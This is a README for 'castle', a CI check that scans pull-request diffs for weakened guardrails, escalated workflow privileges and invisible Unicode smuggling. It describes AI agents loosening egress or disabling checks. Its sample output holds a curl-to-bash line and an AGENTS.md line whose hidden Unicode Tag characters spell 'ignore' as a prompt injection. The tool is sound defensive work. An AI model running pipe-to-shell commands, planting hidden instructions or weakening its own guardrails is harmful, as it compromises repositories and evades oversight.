# castle — PR Trust-Boundary Regression Guard

A zero-dependency, zero-egress **Chainguard Check** that catches pull requests (human or AI agent) that quietly weaken your CI guardrails, escalate CI/CD privileges, or smuggle invisible Unicode instructions into code and agent rule files.

> **Track:** Track 03 — The King (*Secure Your Project with Checks*)  
> **Runtime:** Python 3 stdlib only + `git` · **Network egress:** None (default-deny) · **API keys:** None

---

## Why `castle`?

Existing CI security scanners hunt for known CVEs or legacy misconfigs, but miss **PR-level trust-boundary regressions**:

- **Guardrail self-tampering:** An AI agent editing `.chainguard/ci.yaml` to widen `network.egress` with `*`, weaken `network.policy: destroy` → `deny`, flip a blocking check to `advisory: true`, or delete a check.
- **CI/CD privilege delta:** Newly introduced `permissions: write-all`, `pull_request_target` + PR-head checkout (`pwn-request`), or remote pipe-to-shell (`curl`/`wget ... | bash`).
- **Invisible Unicode smuggling:** Bidirectional override controls (**Trojan Source**), Unicode Tag characters (**hidden LLM prompt injection** in `AGENTS.md` / `CLAUDE.md` / `.cursorrules`), and unexpected zero-width characters.

`castle` runs strictly on the **PR diff** (`CHAINGUARD_BASE_REVISION` → `HEAD`), so it passes quietly on clean or docs-only PRs and never buries teams in legacy noise.

---

## Install in Any Repo (2 Steps)

1. Copy `.chainguard/ci.yaml` and `.chainguard/checks/castle.py` into your repository:
   ```text
   .chainguard/
   ├── ci.yaml
   └── checks/
       └── castle.py
   ```
2. Validate locally with Chainguard's CLI, commit, and open a pull request:
   ```bash
   chainctl checks validate .
   ```

If your repository already has a `.chainguard/ci.yaml`, merge this check block into it:

```yaml
version: 1
environment:
  packages:
    - git
    - python-3.13
checks:
  castle:
    cmd: python3 .chainguard/checks/castle.py
    trigger: [presubmit]
```

> **Optional non-blocking rollout:** Add `advisory: true` under `checks.castle` to report findings on pull requests without blocking merges while onboarding.

---

## Detection Rules

| Rule ID | Category | Scope | What It Catches |
|---|---|---|---|
| `CG-001a` | `egress-widened` | `.chainguard/ci.yaml`, `.chainguard/ci/*.y(a)ml` | New host, wildcard (`*`, `*.domain`), or CIDR added to global or check-level `network.egress` |
| `CG-001b` | `egress-policy-weakened` | `.chainguard/ci.yaml`, `.chainguard/ci/*.y(a)ml` | `network.policy` weakened from `destroy` to `deny` (or removed) |
| `CG-001c` | `check-made-advisory` | `.chainguard/ci.yaml`, `.chainguard/ci/*.y(a)ml` | Existing blocking check changed to `advisory: true` |
| `CG-001d` | `check-removed` | `.chainguard/ci.yaml`, `.chainguard/ci/*.y(a)ml` | Existing check deleted, or config file deleted |
| `CG-002a` | `workflow-write-all` | `.github/workflows/*.y(a)ml` | Newly added `permissions: write-all` |
| `CG-002b` | `pwn-request` | `.github/workflows/*.y(a)ml` | New `pull_request_target` + `actions/checkout` referencing `github.event.pull_request.head.sha`/`ref` |
| `CG-002c` | `pipe-to-shell` | Workflows, `Dockerfile*`, `*.sh`, `*.bash` | Newly added non-comment `curl`/`wget ... \| sh/bash/zsh/dash/ksh/python` |
| `CG-003a` | `bidi-control` | All non-binary, non-lockfile added lines | Bidirectional override/isolate chars (`U+202A`–`U+202E`, `U+2066`–`U+2069`, `U+200E`, `U+200F`, `U+061C`) |
| `CG-003b` | `unicode-tag-smuggling` | All non-binary, non-lockfile added lines | Invisible Unicode Tag chars (`U+E0000`–`U+E007F`) |
| `CG-003c` | `zero-width-hidden` | All non-binary, non-lockfile added lines | Unexpected zero-width chars (`U+200B`, `U+200C`, `U+200D`, `U+2060`, `U+FEFF`) |

**Built-in false-positive safeguards:**
- Legitimate emoji ZWJ sequences (e.g., `👨‍💻`, `🏳️‍🌈`) and UTF-8 BOM at line 1, col 1 are allowed.
- `U+200C` (ZWNJ) adjacent to Arabic/Persian/Indic scripts is allowed.
- Commented lines (`# curl ... | sh`) and Markdown docs are skipped for `CG-002c`.
- Existing unchanged `pull_request_target` workflows are ignored (`CG-002b` is delta-only).
- Binary files and lockfiles (`package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `uv.lock`, `poetry.lock`, `go.sum`, `Cargo.lock`) are skipped.
- Hardening changes (removing egress hosts, adding new checks, changing `advisory: true` → `false`, changing `deny` → `destroy`) pass cleanly.

---

## Verified Example Output

*Captured from our local unseen-repo simulation (Go repository containing only copied `.chainguard/` files, detached `HEAD`, `CHAINGUARD_BASE_REVISION` set):*

```text
castle: FAILED (5 trust-boundary regression(s) found)

[ERROR] CG-001c (check-made-advisory) .chainguard/ci.yaml:10
  Check 'castle' changed from blocking to 'advisory: true'.
  Snippet: advisory: true
  Fix:     Restore blocking enforcement or document explicit security sign-off.

[ERROR] CG-001a (egress-widened) .chainguard/ci.yaml:13
  Check 'castle' added new network.egress host '*' (wildcard allows any domain!).
  Snippet: - *
  Fix:     Remove unnecessary egress hosts and allowlist only exact required domains.

[ERROR] CG-002a (workflow-write-all) .github/workflows/ci.yml:3
  Added over-broad 'permissions: write-all' in workflow.
  Snippet: permissions: write-all
  Fix:     Use least-privilege explicit scopes (e.g., 'permissions: contents: read').

[ERROR] CG-002c (pipe-to-shell) .github/workflows/ci.yml:9
  Added remote pipe-to-shell execution (curl/wget piped to interpreter).
  Snippet: - run: curl -sSL https://example.com/setup.sh | bash
  Fix:     Download the artifact, verify its SHA-256 checksum, then execute it.

[ERROR] CG-003b (unicode-tag-smuggling) AGENTS.md:2 (col 48)
  Found 6 invisible Unicode Tag character(s) (U+E0065..U+E0072) — potential hidden prompt injection.
  Snippet: Keep pull requests minimal and strictly scoped.\U000e0069\U000e0067\U000e006e\U000e006f\U000e0072\U000e0065
  Fix:     Remove invisible Unicode Tag characters immediately.

Summary: 5 error(s). Exit code 1.
```

After fixing all 5 issues and pushing again:

```text
castle: OK (0 trust-boundary regressions against 7e4a78777d60)
```

---

## Reproducible Two-State Demo

Generate a clean local demo repository with `main`, `demo/malicious-pr` (Push 1 — fails), and `demo/fixed-pr` (Push 2 — passes):

```bash
python3 demo/create_demo.py /tmp/castle-demo
```

The script automatically copies only `.chainguard/`, creates all three branches, and runs `castle` in detached `HEAD` mode with `CHAINGUARD_BASE_REVISION` set.

---

## Verification Status (Local vs. Live Chainguard)

### Locally Verified
- `python3 -m unittest discover -s tests -v`: **31 / 31 passed** (positive, negative, adversarial YAML, rename-to-disable, flow-style `network: {...}`, detached `HEAD` + `CHAINGUARD_BASE_REVISION`, Unicode edge cases, filenames with spaces, binary/non-UTF-8 files, single-commit graceful exit).
- `python3 demo/create_demo.py /tmp/castle-demo`: Push 1 (`demo/malicious-pr`) exits `1` with 5 accurate findings; Push 2 (`demo/fixed-pr`) exits `0`.
- Python stdlib-only imports (compatible with Python 3.9–3.14; `.chainguard/ci.yaml` specifies `python-3.13`).
- Executable permissions set on `.chainguard/checks/castle.py` and `demo/create_demo.py`.

### Requires Live Chainguard Verification (`chainctl` not installed locally)
Run these commands once `chainctl` is installed and authenticated:

```bash
# 1. Authenticate & initialize your Chainguard workspace
chainctl develop init

# 2. Validate .chainguard/ci.yaml schema & package names (git, python-3.13)
chainctl checks validate .

# 3. Inspect resolved config & verify zero egress
chainctl checks explain
chainctl checks egress

# 4. Run your live "Best Save" PR
#    Push demo/malicious-pr -> confirm castle FAILS in microVM
#    Push demo/fixed-pr     -> confirm castle PASSES in microVM
```

---

## Local CLI & Testing

```bash
# Run against a specific base revision
python3 .chainguard/checks/castle.py --base HEAD~1

# Emit machine-readable JSON (for MCP / agent loops)
python3 .chainguard/checks/castle.py --base HEAD~1 --json

# Run the full unittest suite
python3 -m unittest discover -s tests -v
```

### Base Revision Resolution Order
1. `--base <rev>` CLI flag
2. `CHAINGUARD_BASE_REVISION` environment variable (set automatically by Chainguard Checks)
3. `HEAD~1` fallback for local multi-commit repos
4. If no base commit exists (e.g., initial single-commit repo), exits `0` cleanly.

---

## Known Limitations

- The built-in YAML parser is intentionally stdlib-only and targets standard indentation-based `.chainguard/ci.yaml` and GitHub Actions workflow structures. Unusual YAML features (anchors/aliases, multi-document `---` streams, flow mappings) are not expanded.
- `CG-002c` detects single-line `curl`/`wget ... | <interpreter>` pipelines; multi-line shell pipelines split across backslash continuations are not joined yet.
- `castle` intentionally does **not** perform secret scanning, CVE scanning, or full-repo SAST — pair it with `gitleaks`, `osv-scanner`, or `zizmor` for those layers.
